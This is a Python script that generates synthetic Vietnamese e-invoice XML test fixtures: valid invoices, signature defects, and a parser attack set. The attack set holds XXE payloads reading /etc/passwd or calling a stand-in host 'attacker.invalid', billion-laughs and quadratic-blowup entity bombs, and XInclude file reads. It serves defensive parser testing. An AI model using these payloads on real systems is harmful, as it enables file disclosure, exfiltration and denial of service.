# ruff: noqa: E501
"""Generate deterministic synthetic e-invoice XML fixtures for M2 (valid, defect and attack sets).

Usage: ``python scripts/gen_m2_fixtures.py`` (run inside the project venv).

All MST values come from ``make_synthetic_mst`` (prefix ``99``); the personal ID is an obviously
fake 12-digit number. Vendor-specific structure is synthetic and tagged ``PENDING_REAL_SAMPLE`` in
``docs/DECISIONS.md``. Output is byte-stable across runs.
"""

from __future__ import annotations

import base64
import hashlib
from dataclasses import dataclass, field
from decimal import ROUND_HALF_UP, Decimal
from pathlib import Path

from vn_invoice_mcp.core.ids import make_synthetic_mst
from vn_invoice_mcp.core.numwords_vi import to_words

ROOT = Path(__file__).resolve().parents[1] / "tests" / "fixtures" / "synthetic"
VALID_DIR = ROOT / "xml"
DEFECT_DIR = ROOT / "xml_defects"
ATTACK_DIR = ROOT / "xml_attacks"

SYNTHETIC_NS = "urn:vn-invoice-mcp:synthetic"
DSIG_NS = "http://www.w3.org/2000/09/xmldsig#"
XADES_NS = "http://uri.etsi.org/01903/v1.3.2#"

C14N = "http://www.w3.org/TR/2001/REC-xml-c14n-20010315"
RSA_SHA256 = "http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"
SHA256 = "http://www.w3.org/2001/04/xmlenc#sha256"
ENVELOPED = "http://www.w3.org/2000/09/xmldsig#enveloped-signature"


def fake_b64(seed: str, size: int) -> str:
    """Deterministic base64 junk of ``size`` bytes (never a real key, digest or certificate)."""
    out = b""
    counter = 0
    while len(out) < size:
        out += hashlib.sha256(f"{seed}:{counter}".encode()).digest()
        counter += 1
    return base64.b64encode(out[:size]).decode("ascii")


def dec(value: Decimal) -> str:
    return format(value, "f")


@dataclass
class Line:
    desc: str
    unit: str
    qty: str
    price: str
    rate: str = "10%"
    nature: str = "1"
    code: str = ""
    extra_tags: str = ""


@dataclass
class Spec:
    name: str
    vendor: str | None
    pbver: str = "2.1.0"
    envelope: str = "hdon"  # bare | hdon | tdiep
    ns: bool = False
    series: str = "C26TAA"
    template: str = "1"
    number: str = "1"
    date: str = "2026-07-15"
    currency: str = "VND"
    fx: str = "1"
    seller_seed: str = "1001"
    seller_branch: str | None = None
    seller_name: str = "CÔNG TY TNHH DỊCH VỤ MẪU ALPHA"
    buyer_tax: str | None = None
    buyer_name: str = "CÔNG TY CỔ PHẦN THỬ NGHIỆM BETA"
    buyer_person: str | None = None
    lines: list[Line] = field(default_factory=list)
    sig: str = "xmldsig"  # xmldsig | xades | mixed | none
    mccqt: bool = True
    related: tuple[str, str, str, str, str] | None = None  # (TCHDon, tpl, series, number, date)
    discount_total: str | None = None
    id_attr: str = "Id"
    defect: str | None = None
    unknown_xml: str = ""


def q(value: Decimal, places: int) -> Decimal:
    return value.quantize(Decimal(1).scaleb(-places), rounding=ROUND_HALF_UP)


def signature_xml(spec: Spec, role: str, style: str, dl_id: str) -> str:
    sig_id = f"Sig-{role}-{spec.name[:2]}"
    props_id = f"SP-{role}-{spec.name[:2]}"
    attr = spec.id_attr
    uri = f"#{dl_id}"
    defect = spec.defect
    refs = []
    digest = (
        ""
        if defect == "missing_digest"
        else f"<DigestValue>{fake_b64(sig_id + 'd', 32)}</DigestValue>"
    )
    if defect == "broken_reference" and role == "NBan":
        uri = "#does-not-exist"
    if defect == "external_reference" and role == "NBan":
        uri = "http://example.invalid/payload.xml"
    refs.append(
        f'<Reference URI="{uri}"><Transforms><Transform Algorithm="{C14N}"/></Transforms>'
        f'<DigestMethod Algorithm="{SHA256}"/>{digest}</Reference>'
    )
    obj = ""
    if style == "xades":
        refs.append(
            f'<Reference Type="http://uri.etsi.org/01903#SignedProperties" URI="#{props_id}">'
            f'<DigestMethod Algorithm="{SHA256}"/>'
            f"<DigestValue>{fake_b64(props_id, 32)}</DigestValue></Reference>"
        )
        obj = (
            f'<Object><QualifyingProperties xmlns="{XADES_NS}" Target="#{sig_id}">'
            f'<SignedProperties {attr}="{props_id}"><SignedSignatureProperties>'
            f"<SigningTime>{spec.date}T09:30:00Z</SigningTime>"
            f"</SignedSignatureProperties></SignedProperties></QualifyingProperties></Object>"
        )
    else:
        obj = (
            f'<Object Id="time-{sig_id}"><SignatureProperties>'
            f'<SignatureProperty Target="#{sig_id}">'
            f"<SigningTime>{spec.date}T09:30:00</SigningTime>"
            f"</SignatureProperty></SignatureProperties></Object>"
        )
    sig_value = (
        ""
        if defect == "missing_signature_value"
        else f"<SignatureValue>{fake_b64(sig_id + 'v', 256)}</SignatureValue>"
    )
    cert = (
        ""
        if defect == "missing_certificate"
        else f"<X509Certificate>{fake_b64(sig_id + 'c', 600)}</X509Certificate>"
    )
    return (
        f'<Signature xmlns="{DSIG_NS}" Id="{sig_id}"><SignedInfo>'
        f'<CanonicalizationMethod Algorithm="{C14N}"/>'
        f'<SignatureMethod Algorithm="{RSA_SHA256}"/>{"".join(refs)}</SignedInfo>'
        f"{sig_value}<KeyInfo><X509Data>{cert}</X509Data></KeyInfo>{obj}</Signature>"
    )


def dscks_xml(spec: Spec, dl_id: str) -> str:
    if spec.sig == "none":
        return ""
    seller_style = {"xmldsig": "xmldsig", "xades": "xades", "mixed": "xmldsig"}[spec.sig]
    auth_style = {"xmldsig": "xmldsig", "xades": "xades", "mixed": "xades"}[spec.sig]
    parts: list[str] = []
    seller_sig = signature_xml(spec, "NBan", seller_style, dl_id)
    if spec.defect == "orphan_signature":
        parts.append(seller_sig)
    elif spec.defect != "missing_seller":
        parts.append(f"<NBan>{seller_sig}</NBan>")
    if spec.mccqt:
        parts.append(f"<CQT>{signature_xml(spec, 'CQT', auth_style, dl_id)}</CQT>")
    return f"<DSCKS>{''.join(parts)}</DSCKS>"


def party_xml(tag: str, name: str, tax: str | None, address: str, extra: str = "") -> str:
    mst = f"<MST>{tax}</MST>" if tax else ""
    return f"<{tag}><Ten>{name}</Ten>{mst}<DChi>{address}</DChi>{extra}</{tag}>"


def invoice_core(spec: Spec, dl_id: str) -> str:
    seller_tax = make_synthetic_mst(spec.seller_seed, branch=spec.seller_branch)
    line_xml = []
    buckets: dict[str, list[Decimal]] = {}
    before = Decimal(0)
    tax_total = Decimal(0)
    for index, line in enumerate(spec.lines, start=1):
        qty, price = Decimal(line.qty), Decimal(line.price)
        amount = q(qty * price, 0) if line.nature != "4" else Decimal(0)
        if line.nature == "3":
            amount = -abs(amount)
        tax = Decimal(0)
        if line.rate.endswith("%") and not line.rate.startswith("KHAC"):
            tax = q(amount * Decimal(line.rate.rstrip("%")) / 100, 0)
        elif line.rate.startswith("KHAC:"):
            tax = q(amount * Decimal(line.rate[5:].rstrip("%")) / 100, 0)
        bucket = buckets.setdefault(line.rate, [Decimal(0), Decimal(0)])
        bucket[0] += amount
        bucket[1] += tax
        before += amount
        tax_total += tax
        code = f"<MHHDVu>{line.code}</MHHDVu>" if line.code else ""
        line_xml.append(
            f"<HHDVu><TChat>{line.nature}</TChat><STT>{index}</STT>{code}"
            f"<THHDVu>{line.desc}</THHDVu><DVTinh>{line.unit}</DVTinh>"
            f"<SLuong>{line.qty}</SLuong><DGia>{line.price}</DGia>"
            f"<ThTien>{dec(amount)}</ThTien><TSuat>{line.rate}</TSuat>{line.extra_tags}</HHDVu>"
        )
    discount = Decimal(spec.discount_total) if spec.discount_total else Decimal(0)
    payable = before + tax_total - discount
    breakdown = "".join(
        f"<LTSuat><TSuat>{rate}</TSuat><ThTien>{dec(vals[0])}</ThTien>"
        f"<TThue>{dec(vals[1])}</TThue></LTSuat>"
        for rate, vals in buckets.items()
    )
    discount_xml = f"<TTCKTMai>{dec(discount)}</TTCKTMai>" if spec.discount_total else ""
    words = to_words(int(abs(payable))) if spec.currency == "VND" else "Bằng chữ ngoại tệ"
    ttkhac = ""
    if spec.vendor:
        ttkhac = (
            f"<TTKhac><TTin><TTruong>NhaCungCapPM</TTruong><DLieu>{spec.vendor}</DLieu>"
            f"<KDLieu>string</KDLieu></TTin></TTKhac>"
        )
    related = ""
    if spec.related:
        kind, tpl, ser, num, rdate = spec.related
        related = (
            f"<TTHDLQuan><TCHDon>{kind}</TCHDon><KHMSHDCLQuan>{tpl}</KHMSHDCLQuan>"
            f"<KHHDCLQuan>{ser}</KHHDCLQuan><SHDCLQuan>{num}</SHDCLQuan>"
            f"<NLHDCLQuan>{rdate}</NLHDCLQuan><GChu>Điều chỉnh/thay thế (synthetic)</GChu>"
            f"</TTHDLQuan>"
        )
    buyer_extra = f"<HVTNMHang>{spec.buyer_person}</HVTNMHang>" if spec.buyer_person else ""
    buyer_tax = spec.buyer_tax
    if spec.defect == "missing_required":
        head = f"<PBan>{spec.pbver}</PBan>"
    else:
        head = (
            f"<PBan>{spec.pbver}</PBan><THDon>Hóa đơn giá trị gia tăng</THDon>"
            f"<KHMSHDon>{spec.template}</KHMSHDon><KHHDon>{spec.series}</KHHDon>"
            f"<SHDon>{spec.number}</SHDon><NLap>{spec.date}</NLap>"
        )
    head += f"<DVTTe>{spec.currency}</DVTTe><TGia>{spec.fx}</TGia><HTTToan>3</HTTToan>"
    return (
        f'<DLHDon {spec.id_attr}="{dl_id}">'
        f"<TTChung>{head}{related}{ttkhac}</TTChung>"
        f"<NDHDon>{party_xml('NBan', spec.seller_name, seller_tax, 'Số 1 Đường Mẫu, Hà Nội', '<SDThoai>0900000001</SDThoai><DCTDTu>ketoan@alpha.example.invalid</DCTDTu>')}"
        f"{party_xml('NMua', spec.buyer_name, buyer_tax, 'Số 2 Đường Thử, TP.HCM', buyer_extra)}"
        f"<DSHHDVu>{''.join(line_xml)}</DSHHDVu>"
        f"<TToan><THTTLTSuat>{breakdown}</THTTLTSuat>"
        f"<TgTCThue>{dec(before)}</TgTCThue><TgTThue>{dec(tax_total)}</TgTThue>{discount_xml}"
        f"<TgTTTBSo>{dec(payable)}</TgTTTBSo><TgTTTBChu>{words}</TgTTTBChu></TToan>"
        f"{spec.unknown_xml}</NDHDon></DLHDon>"
    )


def invoice_unit(spec: Spec, suffix: str = "") -> str:
    """Return the `<HDon>` (or bare `<DLHDon>`) element text for one invoice."""
    dl_id = f"DLHDon-{spec.name[:2]}{suffix}"
    core = invoice_core(spec, dl_id)
    if spec.envelope == "bare":
        return core
    mccqt = ""
    if spec.mccqt:
        code = "00" + hashlib.sha256(f"{spec.name}{suffix}".encode()).hexdigest()[:32].upper()
        mccqt = f"<MCCQT>{code}</MCCQT>"
    return f"<HDon>{core}{mccqt}{dscks_xml(spec, dl_id)}</HDon>"


def render(spec: Spec, *, extra_units: tuple[Spec, ...] = ()) -> str:
    ns = f' xmlns="{SYNTHETIC_NS}"' if spec.ns else ""
    units = [invoice_unit(spec)] + [
        invoice_unit(extra, suffix=f"-{i}") for i, extra in enumerate(extra_units, 2)
    ]
    if spec.envelope == "tdiep":
        body = (
            f"<TDiep{ns}><TTChung><PBan>{spec.pbver}</PBan><MNGui>SYN-SENDER</MNGui>"
            f"<MNNhan>SYN-RECEIVER</MNNhan><MLTDiep>200</MLTDiep></TTChung>"
            f"<DLieu>{''.join(units)}</DLieu></TDiep>"
        )
    elif spec.envelope == "hdon":
        body = units[0].replace("<HDon>", f"<HDon{ns}>", 1)
    else:
        body = units[0].replace("<DLHDon ", f"<DLHDon{ns} ", 1)
    return f'<?xml version="1.0" encoding="UTF-8"?>\n{body}\n'


def write(directory: Path, name: str, content: str | bytes) -> None:
    directory.mkdir(parents=True, exist_ok=True)
    data = content.encode("utf-8") if isinstance(content, str) else content
    (directory / name).write_bytes(data)


def base_lines() -> list[Line]:
    return [
        Line("Dịch vụ tư vấn phần mềm", "Gói", "2", "1500000", code="DV01"),
        Line("Phí bảo trì hệ thống", "Tháng", "1", "500000", code="DV02"),
    ]


def build_valid() -> None:
    s01 = Spec(
        "01_viettel_sinvoice_2_1_0_xmldsig_original",
        "Viettel SInvoice (synthetic)",
        lines=base_lines(),
    )
    write(VALID_DIR, f"{s01.name}.xml", render(s01))

    s02 = Spec(
        "02_vnpt_2_1_0_tdiep_wrapped_ns",
        "VNPT Invoice (synthetic)",
        envelope="tdiep",
        ns=True,
        sig="mixed",
        number="25",
        seller_seed="2002",
        lines=[
            Line("Vé máy bay nội địa", "Vé", "3", "1200000", rate="8%"),
            Line("Phụ phí", "Lần", "1", "100000", rate="0%"),
            Line("Sách tham khảo", "Cuốn", "4", "50000", rate="5%"),
        ],
    )
    write(VALID_DIR, f"{s02.name}.xml", render(s02))

    s03 = Spec(
        "03_misa_2_1_1_xades_ktpvdc_mix",
        "MISA meInvoice (synthetic)",
        pbver="2.1.1",
        ns=True,
        sig="xades",
        date="2026-09-15",
        number="102",
        seller_seed="3003",
        lines=[
            Line("Hàng hóa chịu thuế", "Cái", "10", "100000", rate="10%"),
            Line("Hàng hóa không chịu thuế", "Cái", "2", "250000", rate="KCT"),
            Line("Hàng hóa không kê khai nộp thuế", "Cái", "1", "300000", rate="KKKNT"),
            Line("Dịch vụ không thuộc phạm vi điều chỉnh", "Lần", "1", "700000", rate="KTPVDC"),
            Line("Dịch vụ thuế suất khác", "Lần", "1", "1000000", rate="KHAC:3.5%"),
        ],
    )
    write(VALID_DIR, f"{s03.name}.xml", render(s03))

    s04 = Spec(
        "04_viettel_2_1_1_adjustment",
        "Viettel SInvoice (synthetic)",
        pbver="2.1.1",
        sig="xades",
        date="2026-09-20",
        number="7",
        series="C26DAA",
        related=("2", "1", "C26TAA", "1", "2026-07-15"),
        lines=[Line("Điều chỉnh giảm giá dịch vụ", "Gói", "1", "-300000", code="DC01")],
    )
    write(VALID_DIR, f"{s04.name}.xml", render(s04))

    s05 = Spec(
        "05_vnpt_2_1_0_replacement",
        "VNPT Invoice (synthetic)",
        date="2026-07-20",
        number="26",
        seller_seed="2002",
        related=("1", "1", "C26TAA", "25", "2026-07-15"),
        lines=[Line("Vé máy bay nội địa (thay thế)", "Vé", "3", "1200000", rate="8%")],
    )
    write(VALID_DIR, f"{s05.name}.xml", render(s05))

    s06 = Spec(
        "06_misa_2_1_1_personal_cccd_buyer_branch_seller",
        "MISA meInvoice (synthetic)",
        pbver="2.1.1",
        sig="xades",
        date="2026-09-16",
        number="103",
        seller_seed="3003",
        seller_branch="001",
        buyer_tax="096999000111",
        buyer_name="",
        buyer_person="NGUYỄN VĂN MẪU",
        lines=[Line("Dịch vụ cá nhân", "Lần", "1", "800000", rate="8%")],
    )
    write(VALID_DIR, f"{s06.name}.xml", render(s06))

    s07 = Spec(
        "07_bare_dlhdon_no_signature",
        None,
        envelope="bare",
        sig="none",
        mccqt=False,
        number="0000009",
        lines=[Line("Hàng bán lẻ", "Cái", "5", "20000", rate="10%")],
    )
    write(VALID_DIR, f"{s07.name}.xml", render(s07))

    s08 = Spec(
        "08_usd_promo_discount_note_unknown_tags",
        None,
        sig="xmldsig",
        mccqt=False,
        currency="USD",
        fx="25000",
        number="31",
        discount_total="0",
        unknown_xml="<TTThemMoi><TruongLa>giá trị lạ</TruongLa></TTThemMoi>",
        lines=[
            Line(
                "Gói dịch vụ quốc tế",
                "Gói",
                "1.5",
                "200",
                rate="10%",
                extra_tags="<TruongLaDong>x</TruongLaDong>",
            ),
            Line("Hàng khuyến mại", "Cái", "1", "0", nature="2"),
            Line("Chiết khấu thương mại", "Lần", "1", "20", nature="3"),
            Line("Ghi chú giao hàng", "", "1", "0", nature="4"),
        ],
    )
    write(VALID_DIR, f"{s08.name}.xml", render(s08))

    s09a = Spec(
        "09_tdiep_multi_invoice",
        "VNPT Invoice (synthetic)",
        envelope="tdiep",
        number="40",
        seller_seed="2002",
        lines=[Line("Mặt hàng A", "Cái", "1", "100000")],
    )
    s09b = Spec(
        "09_tdiep_multi_invoice",
        "VNPT Invoice (synthetic)",
        number="41",
        seller_seed="2002",
        lines=[Line("Mặt hàng B", "Cái", "2", "100000")],
    )
    write(VALID_DIR, "09_tdiep_multi_invoice.xml", render(s09a, extra_units=(s09b,)))

    base = render(s01)
    write(VALID_DIR, "10_utf8_bom.xml", b"\xef\xbb\xbf" + base.encode("utf-8"))
    declared16 = base.replace('encoding="UTF-8"', 'encoding="UTF-16"')
    write(VALID_DIR, "11_utf16_le_bom.xml", b"\xff\xfe" + declared16.encode("utf-16-le"))
    write(VALID_DIR, "12_utf16_be_bom.xml", b"\xfe\xff" + declared16.encode("utf-16-be"))
    write(
        VALID_DIR,
        "13_cp1258_declared.xml",
        base.replace('encoding="UTF-8"', 'encoding="windows-1258"').encode(
            "cp1258", errors="xmlcharrefreplace"
        ),
    )
    for attr, number in (("ID", "14"), ("id", "15")):
        spec = Spec(
            f"{number}_id_attr_{attr}",
            "Viettel SInvoice (synthetic)",
            id_attr=attr,
            number=number,
            lines=base_lines(),
        )
        write(VALID_DIR, f"{number}_id_attr_{attr}.xml", render(spec))


def build_defects() -> None:
    for defect in (
        "missing_signature_value",
        "broken_reference",
        "missing_certificate",
        "missing_seller",
        "missing_digest",
        "external_reference",
        "orphan_signature",
    ):
        spec = Spec(f"sig_{defect}", None, defect=defect, lines=base_lines())
        write(DEFECT_DIR, f"sig_{defect}.xml", render(spec))
    write(
        DEFECT_DIR,
        "missing_required_fields.xml",
        render(Spec("miss", None, defect="missing_required", lines=base_lines())),
    )
    write(
        DEFECT_DIR,
        "no_invoice_root.xml",
        '<?xml version="1.0" encoding="UTF-8"?>\n<ThongBao><NoiDung>Không phải hóa đơn</NoiDung></ThongBao>\n',
    )
    write(
        DEFECT_DIR,
        "tdiep_without_hdon.xml",
        '<?xml version="1.0" encoding="UTF-8"?>\n<TDiep><TTChung><PBan>2.1.0</PBan></TTChung><DLieu><TBao>không có hóa đơn</TBao></DLieu></TDiep>\n',
    )
    body = render(Spec("cp", None, lines=base_lines(), sig="none", mccqt=False)).replace(
        '<?xml version="1.0" encoding="UTF-8"?>\n', ""
    )
    write(
        DEFECT_DIR, "cp1258_no_declaration.xml", body.encode("cp1258", errors="xmlcharrefreplace")
    )
    dup = render(Spec("dup", None, lines=base_lines())).replace(
        "</HDon>", '<Phantom Id="DLHDon-du"/></HDon>', 1
    )
    write(DEFECT_DIR, "sig_duplicate_id.xml", dup)


def build_attacks() -> None:
    header = '<?xml version="1.0" encoding="UTF-8"?>\n'
    write(
        ATTACK_DIR,
        "xxe_file.xml",
        header
        + '<!DOCTYPE HDon [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n<HDon><DLHDon><TTChung><SHDon>&xxe;</SHDon></TTChung></DLHDon></HDon>\n',
    )
    write(
        ATTACK_DIR,
        "xxe_http.xml",
        header
        + '<!DOCTYPE HDon [<!ENTITY xxe SYSTEM "http://attacker.invalid/steal">]>\n<HDon><DLHDon><TTChung><SHDon>&xxe;</SHDon></TTChung></DLHDon></HDon>\n',
    )
    laughs = ['<!ENTITY lol "lol">']
    for level in range(1, 10):
        refs = f"&lol{level - 1};" * 10 if level > 1 else "&lol;" * 10
        laughs.append(f'<!ENTITY lol{level} "{refs}">')
    write(
        ATTACK_DIR,
        "billion_laughs.xml",
        header
        + "<!DOCTYPE lolz ["
        + "".join(laughs)
        + "]>\n<HDon><DLHDon><TTChung><SHDon>&lol9;</SHDon></TTChung></DLHDon></HDon>\n",
    )
    write(
        ATTACK_DIR,
        "quadratic_blowup.xml",
        header
        + '<!DOCTYPE bomb [<!ENTITY a "'
        + "A" * 2000
        + '">]>\n<HDon><DLHDon><TTChung><SHDon>'
        + "&a;" * 500
        + "</SHDon></TTChung></DLHDon></HDon>\n",
    )
    write(
        ATTACK_DIR,
        "parameter_entity.xml",
        header
        + '<!DOCTYPE HDon [<!ENTITY % remote SYSTEM "http://attacker.invalid/x.dtd"> %remote;]>\n<HDon><DLHDon/></HDon>\n',
    )
    write(ATTACK_DIR, "doctype_only.xml", header + "<!DOCTYPE HDon>\n<HDon><DLHDon/></HDon>\n")
    write(
        ATTACK_DIR,
        "xinclude.xml",
        header
        + '<HDon xmlns:xi="http://www.w3.org/2001/XInclude"><DLHDon><xi:include href="file:///etc/passwd" parse="text"/></DLHDon></HDon>\n',
    )
    depth = 120
    write(
        ATTACK_DIR,
        "deep_nesting.xml",
        header + "<HDon>" + "<n>" * depth + "x" + "</n>" * depth + "</HDon>\n",
    )
    utf16 = (
        header.replace("UTF-8", "UTF-16")
        + '<!DOCTYPE HDon [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n<HDon><DLHDon><TTChung><SHDon>&xxe;</SHDon></TTChung></DLHDon></HDon>\n'
    )
    write(ATTACK_DIR, "utf16_doctype_xxe.xml", b"\xff\xfe" + utf16.encode("utf-16-le"))
    truncated = render(Spec("tr", None, lines=base_lines()))
    write(ATTACK_DIR, "truncated.xml", truncated[: len(truncated) // 2])
    write(ATTACK_DIR, "not_xml.xml", "Đây không phải là XML, chỉ là văn bản thường.\n")
    write(ATTACK_DIR, "blank.xml", "   \n")
    write(
        ATTACK_DIR,
        "undecodable_bytes.xml",
        b'<?xml version="1.0" encoding="UTF-8"?>\n<HDon>\x81\x8d\x8f</HDon>\n',
    )
    write(
        ATTACK_DIR,
        "null_byte.xml",
        b'<?xml version="1.0" encoding="UTF-8"?>\n<HDon>a\x00b</HDon>\n',
    )
    write(ATTACK_DIR, "undefined_entity.xml", header + "<HDon>&undefined;</HDon>\n")
    write(ATTACK_DIR, "mismatched_tags.xml", header + "<HDon><DLHDon></HDon></DLHDon>\n")


def main() -> int:
    build_valid()
    build_defects()
    build_attacks()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
